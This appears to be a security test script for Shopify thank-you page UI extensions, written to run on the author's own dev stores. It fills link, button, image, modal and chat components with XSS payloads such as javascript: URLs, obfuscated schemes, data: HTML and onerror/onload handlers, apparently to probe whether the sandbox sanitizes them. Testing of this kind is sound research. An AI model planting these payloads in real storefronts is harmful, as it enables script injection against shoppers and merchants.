// Shopify thank-you page UI extension test, own dev stores only (intent 8368). Part comes from ?p= in the script address.
(function(){
 var st=''; try{ throw new Error('x'); }catch(e){ st=String(e.stack); }
 var m=/[?&]p=([a-z0-9-]+)/i.exec(st), P=m?m[1]:'none';
 var J='javascript:alert(document.domain)';
 var V={https:'https://example.com/zqok',js:J,tab:'\tjava\nscript:alert(document.domain)',data:'data:text/html,<script>alert(1)</scr'+'ipt>',chk:'shopify:checkout'+J};
 var H='<img src=zq onerror=alert(document.domain)><svg onload=alert(document.domain)>';
 function el(t,a,k){ var e=document.createElement(t); for(var i in a||{}) e.setAttribute(i,a[i]); (k||[]).forEach(function(c){ e.appendChild(typeof c==='string'?document.createTextNode(c):c); }); return e; }
 function links(){ var r=[]; for(var k in V){ r.push(el('s-link',{href:V[k]},['L '+k])); r.push(el('s-button',{href:V[k]},['B '+k])); r.push(el('s-clickable',{href:V[k]},['C '+k])); } r.push(el('s-image',{src:J,alt:H})); r.push(el('s-text',{},[H])); return r; }
 function nw(t){
  var b=document.body, tag='zqdone '+P+' '+t;
  if(P==='links') links().forEach(function(x){ b.appendChild(x); });
  else if(P==='ann') return b.appendChild(el('s-announcement',{heading:H,label:H},links().concat([el('s-text',{},[tag])])));
  else if(P==='chat') return b.appendChild(el('s-chat',{src:'https://example.com/zqchat',href:J,srcdoc:H,label:H,title:H}));
  else { var id='zq-'+P; b.appendChild(el('s-button',{commandfor:id,command:P==='tooltip'?'--auto':'--show',interestfor:id},['Open '+P])); b.appendChild(el('s-'+P,{id:id,heading:H,accessibilitylabel:H,src:J,srcdoc:H,href:J},links())); }
  b.appendChild(el('s-text',{},[tag]));
 }
 function old(c){
  var id=10;
  function T(s){ return {id:String(id++),kind:2,text:s}; }
  function N(t,p,k){ return {id:String(id++),kind:1,type:t,props:p||{},children:k||[]}; }
  function L(){ var r=[]; for(var k in V){ r.push(N('Link',{to:V[k]},[T('L '+k)])); r.push(N('Button',{to:V[k]},[T('B '+k)])); } r.push(N('Image',{source:J,accessibilityDescription:H})); r.push(N('Text',{},[T(H)])); return r; }
  var w={omodal:'Modal',osheet:'Sheet',opopover:'Popover',otooltip:'Tooltip'}[P];
  var ov={id:String(id++),kind:3,children:[N(w,{id:'zq'+w,title:H,heading:H,accessibilityLabel:H,padding:true,src:J,srcdoc:H},w==='Tooltip'?[T(H)]:L())]};
  c.channel(0,[N('Button',{overlay:ov},[T('Open old '+w)]),N('Text',{},[T('zqdone '+P)])]);
 }
 ['purchase.thank-you.block.render','purchase.thank-you.header.render-after','purchase.thank-you.footer.render-after','purchase.thank-you.announcement.render','purchase.thank-you.chat.render','purchase.thank-you.customer-information.render-after','purchase.thank-you.cart-line-list.render-after','purchase.thank-you.cart-line-item.render-after'].forEach(function(t){ shopify.extend(t,function(a){ return P.charAt(0)==='o'?old(a):nw(t); }); });
})();